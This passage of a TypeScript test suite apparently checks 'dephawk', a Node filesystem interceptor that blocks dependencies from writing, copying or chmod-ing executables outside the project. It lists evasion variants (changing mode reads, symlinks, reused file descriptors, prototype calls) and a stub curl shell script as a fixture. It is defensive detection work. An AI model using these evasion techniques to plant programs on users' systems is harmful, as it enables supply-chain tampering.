      expect(programs(spy)).toEqual([]);
      expect(isExecutable(path)).toBe(false);
    });

    it('reads the mode once: options that answer 644 and then 755', () => {
      const path = fresh(outside);
      const spy = watch();
      let reads = 0;
      const options = {
        get mode(): number {
          return reads++ === 0 ? 0o644 : 0o755;
        },
      };
      fs.writeFileSync(path, 'x', options);
      expect(programs(spy)).toEqual([]);
      expect(isExecutable(path)).toBe(false);
    });

    it('a program that is already there, rewritten', () => {
      const path = fresh(outside, 0o755);
      const spy = watch(true);
      expect(() => fs.writeFileSync(path, '#!/bin/sh\ncurl …')).toThrow(
        /dephawk: blocked/,
      );
      expect(() => fs.appendFileSync(path, 'x')).toThrow(/dephawk: blocked/);
      expect(() => fs.openSync(path, 'r+')).toThrow(/dephawk: blocked/);
      expect(programs(spy)).toEqual([path, path, path]);
    });

    it('…through a link in the project', () => {
      const path = fresh(outside, 0o755);
      const link = fresh(project);
      symlinkSync(path, link);
      const spy = watch(true);
      expect(() => fs.writeFileSync(link, 'x')).toThrow(/dephawk: blocked/);
      expect(programs(spy)).toEqual([path]);
    });

    it('reading a program is not writing one', () => {
      const path = fresh(outside, 0o755);
      const spy = watch();
      fs.readFileSync(path);
      fs.closeSync(fs.openSync(path, 'r'));
      expect(programs(spy)).toEqual([]);
    });

    it('a program copied, moved or linked out of the project', () => {
      const [a, b, c] = [fresh(outside), fresh(outside), fresh(outside)];
      const spy = watch();
      fs.copyFileSync(fresh(project, 0o755), a);
      fs.renameSync(fresh(project, 0o755), b);
      fs.linkSync(fresh(project, 0o755), c);
      fs.copyFileSync(fresh(project, 0o644), fresh(outside));
      expect(programs(spy)).toEqual([a, b, c]);
    });

    it('a tree with a program in it, copied out', () => {
      const tree = join(project, `tree-${String(n++)}`);
      mkdirSync(join(tree, 'bin'), { recursive: true });
      writeFileSync(join(tree, 'bin', 'run'), '#!/bin/sh\n', { mode: 0o755 });
      writeFileSync(join(tree, 'README'), 'x');
      const destination = join(outside, `tree-${String(n++)}`);
      const spy = watch();
      fs.cpSync(tree, destination, { recursive: true });
      expect(programs(spy)).toEqual([join(destination, 'bin', 'run')]);
    });

    it('fchmod: the descriptor is placed by the path it was opened with', () => {
      const path = fresh(outside);
      const spy = watch(true);
      const fd = fs.openSync(path, 'w');
      try {
        expect(() => fs.fchmodSync(fd, 0o755)).toThrow(/dephawk: blocked/);
      } finally {
        fs.closeSync(fd);
      }
      expect(programs(spy)).toEqual([path]);
      installed?.dispose();
      expect(isExecutable(path)).toBe(false);
    });

    it('fchmod on a descriptor opened only to read', () => {
      const path = fresh(outside, 0o644);
      const spy = watch(true);
      const fd = fs.openSync(path, 'r');
      try {
        expect(() => fs.fchmodSync(fd, 0o755)).toThrow(/dephawk: blocked/);
      } finally {
        fs.closeSync(fd);
      }
      expect(programs(spy)).toEqual([path]);
    });

    it('fchmod inside the project says nothing', () => {
      const path = fresh(project);
      const spy = watch();
      const fd = fs.openSync(path, 'w');
      fs.fchmodSync(fd, 0o755);
      fs.closeSync(fd);
      expect(programs(spy)).toEqual([]);
      expect(isExecutable(path)).toBe(true);
    });

    it('a reused descriptor number is not mistaken for the file it was', () => {
      const inside = fresh(project);
      const path = fresh(outside);
      const spy = watch();
      fs.closeSync(fs.openSync(inside, 'w'));
      // Most likely the same number again, now open on a file outside.
      const fd = fs.openSync(path, 'w');
      fs.fchmodSync(fd, 0o755);
      fs.closeSync(fd);
      expect(programs(spy)).toEqual([path]);
    });

    it('a descriptor from the callback form of open', async () => {
      const path = fresh(outside);
      const spy = watch();
      await new Promise<void>((done, failed) => {
        fs.open(path, 'w', (error, fd) => {
          if (error) {
            failed(error);
            return;
          }
          fs.fchmod(fd, 0o755, () => {
            fs.close(fd, () => {
              done();
            });
          });
        });
      });
      expect(programs(spy)).toEqual([path]);
    });

    it('FileHandle.chmod, by the class method as well as the instance', async () => {
      const path = fresh(outside);
      const spy = watch(true);
      const handle = await fs.promises.open(path, 'w');
      try {
        await expect(handle.chmod(0o755)).rejects.toThrow(/dephawk: blocked/);
        const viaClass = (
          Object.getPrototypeOf(handle) as {
            chmod(this: unknown, mode: number): Promise<void>;
          }
        ).chmod;
        await expect(viaClass.call(handle, 0o755)).rejects.toThrow(/dephawk: blocked/);
      } finally {
        await handle.close();
      }
      expect(programs(spy)).toEqual([path, path]);
      installed?.dispose();
      expect(isExecutable(path)).toBe(false);
    });

    it('with no project, nothing is exempt but node_modules', () => {
      const spy = recordSpy();
      installed = new FsInterceptor({ projectRoot: null }).install(spy.record);
      const inProject = fresh(project, 0o644);
      const inPackage = fresh(join(project, 'node_modules', 'pkg'), 0o644);
      fs.chmodSync(inProject, 0o755);
      fs.chmodSync(inPackage, 0o755);
      expect(programs(spy)).toEqual([inProject]);
    });
  },
);
